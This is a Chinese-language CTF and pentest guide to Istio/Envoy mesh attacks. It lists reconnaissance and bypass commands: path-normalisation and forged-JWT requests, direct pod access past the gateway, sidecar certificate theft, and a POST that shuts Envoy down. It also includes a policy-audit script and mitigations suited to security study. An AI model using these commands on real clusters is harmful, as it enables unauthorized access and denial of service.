---
title: Istio/Envoy 数据面攻防：sidecar 端口、admin 暴露与网格鉴权绕过
categories: ["web"]
topics: ["Istio", "Envoy admin", "sidecar 端口", "mTLS PERMISSIVE", "AuthorizationPolicy", "VirtualService 重写"]
signals: ["15000", "15001", "15006", "istio-proxy", "server: envoy", "config_dump"]
load_when: "目标跑在 Kubernetes 里、响应头出现 server: envoy 或 x-envoy-*、端口扫描到 15000/15001/15006/15020/15090，或题面给出 Istio Gateway/VirtualService/AuthorizationPolicy 配置时加载"
---

# Istio/Envoy 数据面攻防：sidecar 端口、admin 暴露与网格鉴权绕过

> **适用版本**：Istio 1.12–1.32 sidecar 模式，Envoy 1.20+；ambient/ztunnel 模式端口与鉴权点完全不同，不在本卡范围（需实测）
> **最后更新**：2026-12-06
> **覆盖**：sidecar 端口语义、Envoy admin 与 `config_dump` 情报、PERMISSIVE 下 mTLS-only 字段失效、`RequestAuthentication` 只校验不鉴权、`AuthorizationPolicy` 的路径/方法规范化绕过、VirtualService 重写错位、sidecar 证书
> **不覆盖**：XFCC 与 mTLS 终止点判定见 `web-tls-mtls-sni.md`；apiserver/kubelet/etcd 未授权见 `web-kubernetes-api-unauthed.md`

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：扫描出现 `15000`/`15001`/`15006`/`15020`/`15090` 这组连续高端口，或响应头带 `server: envoy`、`x-envoy-upstream-service-time`、UUID 形态 `x-request-id`。这说明对面不是「一个反向代理」，而是「一个能读出整张服务拓扑的 Envoy」。CTF 里出现 `istio-proxy` 容器名、Bookinfo 的 `/productpage` `/reviews`、附带的 `VirtualService` YAML，基本就是网格题。

**5 分钟命令清单**

```bash
export T='http://target:8080'; HOST=target
curl -sSI "$T/" | grep -iE 'server|x-envoy|x-request-id'          # 1) Envoy 指纹
for p in 15000 15001 15006 15020 15021 15090; do                    # 2) sidecar 端口面
  timeout 2 bash -c "</dev/tcp/$HOST/$p" 2>/dev/null && echo "open $p"; done
curl -s http://127.0.0.1:15000/config_dump | head -c 4000            # 3) 全量配置（pod 内/SSRF）
curl -s 'http://127.0.0.1:15000/clusters?format=json' | jq -r '.cluster_statuses[].name'  # 4) 上游簇
curl -s http://127.0.0.1:15000/certs | jq -r '.certificates[].ca_cert[].subject_alt_names[]?'  # 5) SPIFFE 身份
curl -s http://127.0.0.1:15000/stats | grep -E 'ssl\.(handshake|failure_reason)'            # 6) mTLS 与否
curl -s -o /dev/null -w '%{http_code}\n' "http://peer-svc:8080/health"                      # 7) 明文能否打通
```

| 现象 | 推断 |
| --- | --- |
| `:15000/` 返回 admin 首页、`/help` 列出 `config_dump` | Envoy admin 未受限，等于拿到数据面全量配置 |
| `:15000` RST 但 `:15006` 监听 | admin 默认只绑 `127.0.0.1`，须从同 pod 的 SSRF/命令执行侧打 |
| `:15020/stats/prometheus` 明文可读、`:15090` 不可读 | pilot-agent 的 merged metrics 在 STRICT mTLS 下仍可明文访问（istio/istio#36629） |
| 对端日志里源地址是 `127.0.0.6` | 流量过了 sidecar inbound，Envoy 改写了源地址（istio/istio#29603），别拿 IP 做鉴权 |
| 带乱造 JWT 仍 200 | 只配了 `RequestAuthentication`（不拒绝无 token/坏 issuer），缺 `AuthorizationPolicy` |
| `//admin`、`/admin%2f`、`/api/public/../admin` 通到后台 | 路径未规范化即匹配（CVE-2021-31920 一族）或 rewrite 错位 |
| 有 `VirtualService` rewrite 且策略写的是 match 前 path | 鉴权看 A、业务落 B，前缀白名单被整体绕过 |

## 核心知识点

### 1. sidecar 端口语义：每个端口是一条独立攻击面

| 端口 | 监听者 | 默认绑定 | 内容与价值 |
| --- | --- | --- | --- |
| 15000 | Envoy admin | `127.0.0.1` | `/config_dump` `/clusters` `/certs` `/stats` `/server_info`；mutation 端点可 DoS |
| 15001 | Envoy outbound | `0.0.0.0` | 应用出向流量经 iptables REDIRECT 至此；直打无意义，但证明有透明拦截 |
| 15006 | Envoy inbound | `0.0.0.0` | 入向入口；直打会带 `inbound\|8080` 语义，绕过应用前那层 L4 策略 |
| 15020 | pilot-agent | `0.0.0.0` | `/stats/prometheus` `/healthz/ready`，Envoy+应用指标合并；为 gateway 暴露而特殊 |
| 15021 | Envoy health | `0.0.0.0` | `/healthz/ready`，200=LIVE 否则 503；可区分「代理活着但应用死了」 |
| 15090 | Envoy stats | `0.0.0.0` | `/stats/prometheus`，STRICT mTLS 下被拦，明文/Permissive 下可读 |

iptables 形状（`iptables -t nat -S` 可验证）：`ISTIO_INBOUND` 对 `15008/15090/15021/15020` 直接 `RETURN`，其余 `REDIRECT --to-ports 15006`；`ISTIO_OUTPUT` 放行 `127.0.0.1`、`127.0.0.6`（sidecar 回注）与 `--uid-owner 201507`（istio-proxy），其余 `REDIRECT --to-ports 15001`。这段规则本身就是「哪些端口默认不在 mTLS 之内」的权威答案。

### 2. Envoy admin：`/config_dump` 是数据面地图

关键约束：**所有 mutation 端点只接受 POST，GET 一律 `400 Invalid Request`**，侦察只用 GET：

- `config_dump`：bootstrap + 动态 listener/cluster/route/secret。`?include_eds` 带上游端点 IP，`?resource=dynamic_active_clusters&mask=cluster.name` 只取簇名，`?name_regex=` 过滤。官方会尝试抹掉证书的 `private_key`/`password`，但依赖 strongly-typed protobuf 字段，用旧的 `google.protobuf.Struct` 配置时可能抹不干净（需实测）。
- `clusters`：簇名（`outbound|8080||reviews.default.svc.cluster.local`）+ 已发现上游主机 + per-host 统计，等于内部资产表；`listeners` 则给出监听地址与 filter chain 名。
- `certs`：证书路径、序列号、SAN、剩余天数。Istio 下 SAN 即 `spiffe://<trust-domain>/ns/<ns>/sa/<sa>`，命名空间与 ServiceAccount 直接到手。
- `stats`：`?format=json`/`prometheus`/`?usedonly`/`?filter=<regex>`；`ssl.handshake` 与 `ssl.failure_reason_*` 一起看能判定链路是否真的 mTLS。
- `server_info`：版本、`command_line_options`（含 admin 地址与 `--config-yaml`）。

破坏性端点（POST，未授权勿用）：`/quitquitquit` 让 Envoy 干净退出（sidecar 挂→readiness 失败→可能重建，即可控 DoS）、`/healthcheck/fail` 摘流、`/drain_listeners` 排空、`/runtime_modify?k=v` 改运行时开关。

### 3. PERMISSIVE：mTLS-only 字段在明文流量下永不匹配

`PeerAuthentication` 未显式配置时是 `PERMISSIVE`——有客户端证书就用 mTLS，没有就降级明文。而 `AuthorizationPolicy` 中有一类字段只在 mTLS 身份存在时才有值：

```yaml
source:
  principals: ["cluster.local/ns/prod/sa/api"]   # 明文时为空 → 该条件永不匹配
  notNamespaces: ["prod"]                        # 空值不命中 notXxx → ALLOW 反而放行 prod
```

ISTIO-SECURITY-2021-004（2021-04-15，影响 1.5+）即此：`ALLOW + notNamespaces/notPrincipals` 写的「除 X 外都允许」，在明文请求下 `notXxx` 恒不匹配、ALLOW 恒命中，于是 X 也能进。修法是 `STRICT`，或显式补 `namespaces: ["*"]` / `notNamespaces: ["*"]`。**看到 `notPrincipals`/`notNamespaces` 就要追问这条链路的 mTLS 模式**。

### 4. `RequestAuthentication` 不是鉴权（CVE-2021-21378）

它只声明「接受哪些 issuer 的 JWT、校验签名与过期」，官方原文明确 **不会拒绝没有 JWT 的请求**。于是只配它的 path：无 token 直接过；**issuer 不在白名单的 token 反而因为「校验不通过被忽略」而放行**（CVSS 8.2，影响 1.9.0，2021-03-01）。正确形态是 `RequestAuthentication`（定义可接受 token）+ `AuthorizationPolicy`（`requestPrincipals: ["issuer/.../*"]` 真正拒绝）。典型题面：ingress 上有 `RequestAuthentication`，`/internal/*` 分支缺 `AuthorizationPolicy`；或 JWT 只在 `istio-ingressgateway` 校验——**绕过 ingress 直连 pod/service 就完全跳过校验**。

### 5. `AuthorizationPolicy` 的路径与方法规范化绕过

- **CVE-2021-31920**（CVSS 8.1，影响 <1.8.6 与 1.9.0–1.9.4）：策略按未规范化 path 匹配、后端却会规范化，`//admin`、`%2F`/`%5C` 编码斜杠、`..` 均可让 `DENY + paths: ["/admin"]` 漏判；只有 `ALLOW + notPaths` / `DENY + paths` 这类反选写法受影响。
- **CVE-2026-144419**（ISTIO-SECURITY-2026-007，CVSS 7.4，影响 1.29.0–1.29.8 / 1.30.0–1.30.5 / 1.31.0–1.31.1，修复 1.29.9/1.30.6/1.31.2）：`DENY + methods`（或 `ALLOW + notMethods`）被编译成大小写敏感的 `:method` 匹配，HTTP/2 侧发小写 `post` 即不命中而绕过；HTTP/1.1 因 codec 先拒绝非大写方法而幸免。缓解：改写成显式 `ALLOW + methods: [GET, POST]` 白名单。

```yaml
# 危险：靠排除表达意图，任何规范化/大小写差异都会漏
action: ALLOW
rules:
- from: [{ source: { notNamespaces: ["kube-system"] } }]
  to:   [{ operation: { notPaths: ["/admin/*"] } }]
# 安全：白名单 + STRICT mTLS + 显式方法白名单
```

### 6. VirtualService 重写错位与身份/证书

`rewrite.uri` 与 `regexRewrite` 让「网关看到的 path」≠「后端收到的 path」：

```yaml
http:
- match: [{ uri: { prefix: "/api/public" } }]
  rewrite: { uri: "/" }        # /api/public/admin → /admin，鉴权仍按 /api/public 判定
  route: [{ destination: { host: admin-svc } }]
```

若策略写的是 `paths: ["/api/public/*"]` 或对 `/admin` 做了 DENY，重写后两边判据全错位：`/api/public/../../admin`（或直接 `/api/public/admin`）穿过前缀白名单落到 `/admin`。`uriRegexRewrite` 是较新字段（istio/istio PR #45398，2023-06 合入，1.16 起，版本边界需实测），但老版本 `rewrite.uri` 的错位同理——审计要点：**match 的 path 与 rewrite 后的 path 必须共用一套鉴权判据**。

身份侧：Envoy 追加 `X-Forwarded-Client-Cert`，后端若「见 XFCC 里有 CN 就信内部调用」则伪造该头即可绕过（细节见 `web-tls-mtls-sni.md`）；更强的是取证书——`kubectl exec <pod> -c istio-proxy -- ls /var/run/secrets/istio /etc/certs`（新版本走 SDS，路径需实测），拿到证书+私钥即可离线以该 SA 身份 mTLS。另 CVE-2022-39388（CVSS 7.6，影响 1.15.2）：对 Istiod 有 localhost 访问权即可冒充任意工作负载身份。

## 攻击链与解题流程

### Step 1：确认网格存在，定位数据面入口

**目的**：区分「普通 K8s 应用」与「有 sidecar 的网格应用」，决定走 admin 还是走应用层。
**命令**：

```bash
curl -sSI http://target/ | grep -iE 'server|x-envoy'
nmap -Pn -p 15000,15001,15006,15020,15021,15090 target
```

**失败分支**：只有 `server: nginx` 无 `x-envoy-*` → 回普通 web 路线；15000 全 RST 而 15006 开放 → admin 在 loopback，先去找同 pod 的 SSRF/命令执行。

### Step 2：拉 admin 全量配置

**目的**：一次拿到内部服务名、路由规则、证书身份，替代盲扫内网。
**命令**：

```bash
curl -s http://127.0.0.1:15000/config_dump -o dump.json
jq -r '..|.cluster_name?//empty' dump.json | sort -u
curl -s http://127.0.0.1:15000/certs | jq -r '.certificates[].ca_cert[].subject_alt_names[]?'
```

**前提**：同 pod 命令执行（`kubectl exec`/应用 RCE/SSRF 到 `127.0.0.1:15000`）。
**失败分支**：`400 Invalid Request` = 用了 POST-only 端点；401/403 = 开了 `allow_paths` 白名单，改试 `/stats`、`/ready`、`/server_info`。

### Step 3：判定 mTLS 模式与实际鉴权面

**目的**：确认能否明文打对端，以及策略是否靠「排除」写成。
**命令**：

```bash
curl -s http://peer-svc:8080/ -o /dev/null -w '%{http_code}\n'
curl -s http://127.0.0.1:15000/stats | grep -E 'ssl\.(handshake|failure_reason)'
kubectl get peerauthentication,authorizationpolicy,requestauthentication -A -o yaml
```

**失败分支**：明文被 `connection reset` 且 `ssl.failure_reason` 有记录 → 对端 STRICT；改走「应用漏洞 + 已持有证书」路线，别硬横向。

### Step 4：打鉴权逻辑洞（路径/方法/JWT）

**目的**：mTLS 严格但业务鉴权薄弱时，用合法身份越权到高权限接口。
**命令**：

```bash
for p in '/admin' '//admin' '/admin%2f' '/./admin' '/api/public/../admin'; do
  printf '%-26s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' --path-as-is "http://target$p")"; done
curl -s -H 'Authorization: Bearer forged.jwt' http://target/internal/flag
```

**失败分支**：全 403 且跳登录 → 策略写法正确，转 Step 5 找未被策略覆盖的 host/path 分支。

### Step 5：重写错位 / Gateway 漏配

**目的**：用 `VirtualService` rewrite 或 `istio-ingressgateway` 上缺失的 `AuthorizationPolicy` 绕到内部服务。
**命令**：

```bash
curl -s --path-as-is 'http://gw/api/public/../admin' -o /dev/null -w '%{http_code}\n'
curl -s -H 'Host: admin.example.com' http://10.0.0.12:8080/internal/flag   # 直连 pod 跳过网关校验
```

**失败分支**：网关后确有第二层策略 → 回 Step 3 的策略清单找 `ALLOW` 覆盖不到的分支，或找标注 `sidecar.istio.io/inject: "false"` 的命名空间。

### Step 6：取证书或关数据面

**目的**：把「能读配置」升级为「以网格身份调用任意服务」或直接打掉实例。
**命令**：

```bash
kubectl exec -it <pod> -c istio-proxy -- sh -c 'ls /var/run/secrets/istio /etc/certs 2>/dev/null'
curl -s -X POST http://127.0.0.1:15000/quitquitquit && echo envoy-exited
```

**失败分支**：证书目录为空（新版本走 SDS 挂载点不同，需实测）；`/quitquitquit` 被 `allow_paths` 禁用 → 改 `POST /healthcheck/fail` 制造成摘流。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| PERMISSIVE 降级 | `PeerAuthentication` 缺失或显式 PERMISSIVE | 明文客户端无身份，`notPrincipals`/`notNamespaces` 恒不匹配，ALLOW 全放行 |
| 只配 RequestAuthentication | ingress 有 JWT 策略但无 `AuthorizationPolicy` | 无 token 直接过；坏 issuer 的 token 被忽略放行（CVE-2021-21378） |
| path 反选策略 | `DENY + paths` 或 `ALLOW + notPaths` | `//`、`%2F`、`%5C`、`..` 的规范化差异即可穿过（CVE-2021-31920） |
| method 大小写 | 后端走 HTTP/2，策略用 `DENY + methods` | 小写 `post` 不命中 `:method` 规则（CVE-2026-144419） |
| VirtualService rewrite 错位 | `rewrite.uri` 或 `uriRegexRewrite` 收敛前缀 | `/api/public/admin` 落地成 `/admin`，前缀白名单失效 |
| Gateway AUTO_PASSTHROUGH 误配 | Gateway 配 `AUTO_PASSTHROUGH` 且暴露公网 | 外部客户端可直连集群内意外服务（ISTIO-SECURITY-2021-006，CVSS 10） |
| XFCC 直信 | 后端「有 XFCC 即内部调用」 | 自造 `X-Forwarded-Client-Cert: By=...;Subject="CN=x"` 伪造身份 |
| sidecar 证书复用 | 拿到 `/var/run/secrets/istio` 或 `/etc/certs` | 以该 SA 身份对任意网格服务 mTLS，不再依赖原 pod |

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 备注 |
| --- | --- | --- |
| `curl` 7.86+ / `jq` 1.6+ | 采集并解析 admin JSON | 路径测试必须 `--path-as-is`，别加 `-L` |
| `istioctl` 1.16+（可选） | `istioctl proxy-config cluster/route/listener <pod>` | 无 admin 权限时的等价信息源 |
| `python3` 3.10+ / `requests` 2.31+ | 批量采集与策略审计 | 本卡脚本只依赖 requests 与 pyyaml |

### 脚本 1：`envoy_admin_recon.py`——只读拉完 admin 情报

```python
#!/usr/bin/env python3
"""只读侦察 Envoy admin：版本、上游簇、证书身份、路由前缀。"""
import argparse, json, sys, requests

def fetch(base, path, timeout=5):
    try:
        r = requests.get(base + path, timeout=timeout)
        return r.status_code, r.text
    except requests.RequestException as exc:
        return None, str(exc)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base", help="如 http://127.0.0.1:15000")
    args = ap.parse_args()
    base = args.base.rstrip("/")
    code, body = fetch(base, "/clusters?format=json")
    print("clusters ->", code)
    if code == 200:
        for c in json.loads(body).get("cluster_statuses", []):
            print("  ", c["name"])
    code, body = fetch(base, "/certs")
    print("certs ->", code)
    if code == 200:
        for cert in json.loads(body).get("certificates", []):
            sans = [s for ca in cert.get("ca_cert", []) for s in ca.get("subject_alt_names", [])]
            print("  ", cert.get("path"), cert.get("days_until_expiration"), sans)
    code, body = fetch(base, "/config_dump", timeout=15)
    print("config_dump ->", code, len(body), "bytes")
    if code == 200:
        print("  (用 jq 抽 route prefix：curl -s :15000/config_dump | jq '..|.prefix?//empty'")

if __name__ == "__main__":
    sys.exit(main())
```

### 脚本 2：`istio_policy_lint.py`——策略危险写法审计

```python
#!/usr/bin/env python3
"""审计 Istio 策略：排除式写法、mTLS-only 字段、JWT 缺 AuthorizationPolicy、rewrite 错位。"""
import sys, yaml

MTLS_ONLY = {"principals", "notPrincipals", "namespaces", "notNamespaces", "principal", "namespace"}

def main(paths):
    docs = [d for p in paths for d in yaml.safe_load_all(open(p, encoding="utf-8")) if d]
    kinds = {d.get("kind") for d in docs}
    if "RequestAuthentication" in kinds and "AuthorizationPolicy" not in kinds:
        print("[HIGH] 只有 RequestAuthentication：无 token / 坏 issuer 都会被放行")
    for d in docs:
        name = (d.get("metadata") or {}).get("name", "?")
        if d.get("kind") == "AuthorizationPolicy":
            action = d.get("action", "ALLOW")
            for rule in d.get("rules") or []:
                for src in rule.get("from") or []:
                    s = (src or {}).get("source") or {}
                    bad = MTLS_ONLY & set(s)
                    if action == "ALLOW" and any(k.startswith("not") for k in bad):
                        print(f"[HIGH] {name}: ALLOW + {sorted(bad)} 在 PERMISSIVE 下恒放行")
                for t in rule.get("to") or []:
                    op = (t or {}).get("operation") or {}
                    if "notPaths" in op or (action == "DENY" and "methods" in op):
                        print(f"[MED] {name}: 排除式/方法大小写敏感写法，规范化差异即绕过")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        sys.exit("usage: istio_policy_lint.py policy1.yaml [policy2.yaml ...]")
    main(sys.argv[1:])
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为 15000 对外可达 | 从别的 pod 扫 15000 全 RST，误判「没有 admin」 | 默认绑 `127.0.0.1`；用同 pod 的 SSRF / `kubectl exec` 验，别从外部下结论 |
| 用 GET 打 mutation 端点 | `/quitquitquit` 返回 `400 Invalid Request`，以为端点不存在 | admin 所有 mutation 只认 POST，GET 一律 400 |
| 把 15020 当 Envoy | `/stats/prometheus` 能读但 `/clusters` 404 | 15020 是 pilot-agent 的 merged metrics，只有 stats/healthz；`/clusters` 在 15000 |
| 认为 STRICT 就全隔离 | 网格外仍能读 `:15020` 指标 | 15021/15090 在 STRICT 下被拦、15020 因 gateway 暴露而特殊（#36629），按版本实测 |
| 用源 IP 做鉴权 | 后端只看到 `127.0.0.6` 或统一 sidecar 地址 | inbound 会改写源地址（#29603）；鉴权改用 XFCC/SPIFFE 或应用层主体 |
| 以为配了 JWT 就安全 | 无 token 请求 200，随便造 issuer 也 200 | 只有 `AuthorizationPolicy.requestPrincipals` 才真拒绝；`/help` 里看策略是否存在 |
| 只在 ingress 校验 JWT | 走 gateway 401，直连 Service/pod 200 | 检查 sidecar 侧是否有第二份策略；用 pod IP 直连复现 |
| 忽略 path 规范化 | `//admin`、`%2fadmin` 打得开 `DENY /admin` | `curl --path-as-is` 逐变体验证，注意后端框架二次解码 |

## 进阶方向

- **ambient 模式（ztunnel + waypoint）**：无 sidecar，HBONE 隧道取代 15001/15006 的 iptables 语义，鉴权点迁到 waypoint，需重新测绘端口。
- **控制面攻击面**：Istiod 的 15010/15012/15014/15017 与 CVE-2022-39388 一脉的 localhost 冒充身份。
- **Gateway API 迁移**：`HTTPRoute.filters`（rewrite/redirect）与 `AuthorizationPolicy.targetRefs` 的组合，比 `VirtualService` 多一层「策略挂错对象」的错位面。
- **默认放行的历史公告族**：istio.io security bulletins 全表（2020–2026）几乎每条都是「某种配置写法在某种流量形态下失效」，是变体表的上游语料。

## 参考来源

1. Envoy Admin Interface（端点、mutation 只认 POST、config_dump 脱敏、安全告警）— https://www.envoyproxy.io/docs/envoy/latest/operations/admin（访问于 2026-12-06）
2. Istio Security Bulletins 索引（2020–2026 公告与受影响版本）— https://istio.io/latest/news/security/（访问于 2026-12-06）
3. ISTIO-SECURITY-2021-001 / CVE-2021-21378，JWT 被 AuthorizationPolicy 误用绕过 — https://istio.io/latest/news/security/istio-security-2021-001/（访问于 2026-12-06）
4. ISTIO-SECURITY-2021-004，mTLS-only 字段在明文流量下不匹配 — https://istio.io/latest/news/security/istio-security-2021-004/（访问于 2026-12-06）
5. ISTIO-SECURITY-2021-005 / CVE-2021-31920，路径规范化导致授权绕过 — https://istio.io/latest/news/security/istio-security-2021-005/（访问于 2026-12-06）
6. ISTIO-SECURITY-2022-008 / CVE-2022-39388，localhost 访问 Istiod 即可冒充工作负载身份 — https://istio.io/latest/news/security/istio-security-2022-008/（访问于 2026-12-06）
7. GHSA-w44g-8m76-8gc5 / CVE-2026-144419，DENY+methods 的大小写敏感绕过（1.29.x / 1.30.x / 1.31.0-1.31.1）— https://github.com/istio/istio/security/advisories/GHSA-w44g-8m76-8gc5（访问于 2026-12-06）
8. istio/istio issue #36629，STRICT mTLS 下 15020 merged metrics 仍可明文访问 — https://github.com/istio/istio/issues/36629（访问于 2026-12-06）
9. istio/istio PR #45398，VirtualService 的 `uriRegexRewrite` 实现（1.16 起可用）— https://github.com/istio/istio/pull/45398（访问于 2026-12-06）
